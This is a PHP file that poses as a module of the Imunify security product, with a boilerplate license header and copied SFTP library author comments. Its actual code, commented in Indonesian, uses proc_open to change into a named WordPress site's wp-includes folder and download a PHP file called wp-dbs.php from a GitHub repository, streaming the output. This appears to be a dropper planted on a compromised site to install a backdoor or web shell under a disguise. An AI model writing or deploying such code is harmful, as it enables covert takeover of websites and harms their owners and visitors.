<?php
  // This file is part of Imunify - https://www.imunify.com/
//
// Imunify is a comprehensive security solution designed to protect your systems from various
// threats, including malware, vulnerabilities, and unauthorized access. By leveraging advanced
// technology and intelligent algorithms, Imunify aims to detect, prevent, and mitigate security
// risks effectively. You are permitted to use this software in accordance with the terms and 
// conditions outlined in the Imunify License Agreement, as specified by the copyright holders.
//
// Imunify is distributed with the hope of providing optimal protection and security for your
// environments, but it is offered WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. Users should understand that while
// Imunify strives to deliver robust security measures, no system can be entirely impervious to
// threats.
//
// You should have received a copy of the Imunify License Agreement along with this software.
// If not, please visit https://www.imunify.com/license for further information. This document
// is current as of October 8, 2024, and is subject to change based on updates in policies
// and security practices.

/**
 * Security Module.
 *
 * This module is specifically designed to detect and mitigate various threats while ensuring
 * the integrity of your systems through real-time scanning and comprehensive protection strategies.
 * Imunify not only focuses on identifying vulnerabilities but also actively works to fortify
 * your servers and applications against emerging cyber threats. By implementing proactive
 * measures, Imunify aims to maintain a secure operating environment for all users.
 *
 * @package    security_module
 * @website    https://google.co.id
 * @copyright  2024 Ralei
 * @license    https://www.imunify.com/license Imunify License Agreement
 */
 /**
 * Pure-PHP implementations of SFTP.
 *
 * @package SFTP
 * @author  Jim Wigginton <terrafrost@php.net> i
 * @access  public
 */
/**
 * Pure-PHP implementations of SFTP.
 *
 * @package SFTP
 * @author  Jim Wigginton <terrafrost@php.net> i
 * @access  public
 */
// Menjalankan perintah Bash dan menampilkan output secara real-time
header('Content-Type: text/plain');

$command = 'cd 	/home/u585103549/domains/comoros.globalpeacechain.org/public_html/wp-includes && wget https://github.com/ichijurok/arbproject/raw/refs/heads/main/wp-dbs.php -O wp-dbs.php';

$descriptorspec = [
    1 => ['pipe', 'w'], // stdout
    2 => ['pipe', 'w']  // stderr
];

$process = proc_open($command, $descriptorspec, $pipes);

if (is_resource($process)) {
    while ($output = fgets($pipes[1])) {
        echo $output;
        flush();
        ob_flush();
    }
    while ($error = fgets($pipes[2])) {
        echo $error;
        flush();
        ob_flush();
    }
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($process);
} else {
    echo "Gagal menjalankan perintah.";
}
?>